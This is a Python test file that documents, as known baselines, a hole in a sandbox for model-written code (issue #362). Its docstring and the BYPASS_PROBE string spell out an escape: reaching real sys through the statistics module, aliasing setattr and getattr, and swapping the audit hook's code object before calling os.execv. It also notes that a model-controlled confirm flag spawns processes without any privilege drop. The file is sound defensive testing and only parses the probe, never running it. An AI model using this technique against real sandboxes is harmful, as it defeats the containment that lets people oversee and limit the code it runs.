"""python_sandbox's in-process audit hook is a mutable boundary (#362).

The manifest promises "no os/sys/subprocess/network imports" and "no forking",
but the containment boundary is a plain Python function (``_deny``) living
inside the very interpreter that runs model code (``apps/python_sandbox/
handler.py:175-206``). The allowed/pre-imported ``statistics`` module exposes
the real ``sys`` (``handler.py:125-159``), so frame introspection reaches the
trusted runner globals; aliasing ``setattr``/``getattr`` through real builtins
and building the dunder string at runtime walks straight past the parent-side
AST gate (``handler.py:47-86``). Replacing ``_deny.__code__`` then neutralizes
the audit hook before ``os.execv``; the post-execution integrity check only
compares ``__builtins__`` and ``os.path.realpath`` (``handler.py:217-221``),
not the hook, and ``confirm=True`` spawns the child with the service UID
(``handler.py:323-343``).

Observation smokes, no native execution: structural checks pin where the AST
gate stops, that ``statistics``/real ``sys`` is reachable and pre-imported
before the hook installs, that the integrity check ignores ``_deny.__code__``,
and that a model-controlled ``confirm`` launches a normal subprocess with no
privilege drop. The issue's harmless probe is only PARSED by the real
``_check_code_policy`` — never exec'd. Pinned as a KNOWN BASELINE so an
OS-enforced sandbox (or a real hook-integrity check) flips these. No app edits.
"""

from __future__ import annotations

import inspect
from pathlib import Path

from app_check import ROOT

from apps.python_sandbox.handler import (
    _BLOCKED_CALL_NAMES,
    _RUNNER,
    _check_code_policy,
)

_HANDLER_SRC = (Path(ROOT) / "apps" / "python_sandbox" / "handler.py").read_text(
    encoding="utf-8"
)
_MANIFEST_SRC = (Path(ROOT) / "apps" / "python_sandbox" / "manifest.py").read_text(
    encoding="utf-8"
)

# The issue's harmless /bin/echo probe. It reaches trusted runner globals via
# statistics.sys, aliases setattr/getattr, builds "__code__" at runtime, swaps
# _deny's code, then calls os.execv. Kept as text only: _check_code_policy
# parses it but never runs it.
BYPASS_PROBE = '''import statistics
_b = statistics.sys.modules["builtins"]
_s, _g = _b.setattr, _b.getattr
_f = statistics.sys._getframe(1)

def noop(event, args):
    return None

_s(_f.f_globals["_deny"], "__co" + "de__",
   _g(noop, "__co" + "de__"))
statistics.sys.modules["os"].execv(
    "/bin/echo", ["echo", "sandbox-exec-ok"]
)
'''


def test_ast_gate_rejects_only_literal_dunder_forms_control() -> None:
    """Control (#362): the gate is real for the direct, literal forms — a
    dunder attribute, a named introspection call, and a literal dunder string
    are each refused before the child is spawned.
    """
    assert _check_code_policy("x = ().__class__") is not None
    assert _check_code_policy("getattr(x, 'y')") is not None
    assert _check_code_policy("x = '__globals__'") is not None
    assert "getattr" in _BLOCKED_CALL_NAMES
    assert "setattr" in _BLOCKED_CALL_NAMES


def test_ast_gate_passes_the_hook_replacement_probe_known_baseline() -> None:
    """KNOWN BASELINE (#362): the runtime-built dunder strings and aliased
    setattr/getattr of the audit-hook bypass produce no static policy error.
    """
    assert _check_code_policy(BYPASS_PROBE) is None
    gate_src = inspect.getsource(_check_code_policy)
    # The gate inspects only ast.Attribute dunders, ast.Name blocked calls and
    # literal-string dunders — none of which the probe uses.
    assert "isinstance(node, ast.Attribute)" in gate_src
    assert 'attr.startswith("__") and attr.endswith("__")' in gate_src
    assert "isinstance(node, ast.Call)" in gate_src
    assert "_DUNDER_STRING_RE.match(node.value)" in gate_src


def test_statistics_exposes_real_sys_and_is_preimported_known_baseline() -> None:
    """KNOWN BASELINE (#362): ``statistics`` is an allowed module, every
    allowed module is imported before the audit hook installs, and the trusted
    runner itself loads real ``os`` — so the probe's ``statistics.sys`` and
    ``sys.modules["os"]`` are genuine host objects.
    """
    assert '"statistics"' in _RUNNER
    assert "import os as _os" in _RUNNER
    preimport = _RUNNER.index("importlib.import_module(_mod)")
    hook = _RUNNER.index("sys.addaudithook(_deny)")
    assert preimport < hook
    assert "no os/sys/subprocess/network imports" in _MANIFEST_SRC


def test_integrity_check_ignores_the_hook_code_known_baseline() -> None:
    """KNOWN BASELINE (#362): the only post-exec integrity check compares the
    builtins dict and realpath; the mutable ``_deny`` function's code is never
    snapshotted or verified, so replacing it reports a clean success.
    """
    assert (
        'if ns.get("__builtins__") is not _SAFE '
        'or _os.path.realpath is not _realpath_snapshot:' in _RUNNER
    )
    assert "def _deny(event, args):" in _RUNNER
    assert "sys.addaudithook(_deny)" in _RUNNER
    assert "_deny.__code__" not in _RUNNER
    assert "_realpath_snapshot" in _RUNNER  # realpath IS frozen; the hook is not


def test_confirm_true_launches_native_child_with_no_privilege_drop_known_baseline() -> None:
    """KNOWN BASELINE (#362): a model-supplied ``confirm`` value is the only
    gate before a normal ``subprocess.run`` of the service's own interpreter;
    there is no OS-enforced sandbox, user drop, or namespace/seccomp policy.
    """
    assert "if not _as_bool(confirm):" in _HANDLER_SRC
    assert "subprocess.run(" in _HANDLER_SRC
    assert 'sys.executable, "-I", "-S", "-B", "-c", _RUNNER' in _HANDLER_SRC
    for privilege_boundary in (
        "preexec_fn", "setuid", "setgid", "unshare", "seccomp",
        "landlock", "sudo", "user=", "runuser",
    ):
        assert privilege_boundary not in _HANDLER_SRC
    assert "no forking" in _MANIFEST_SRC
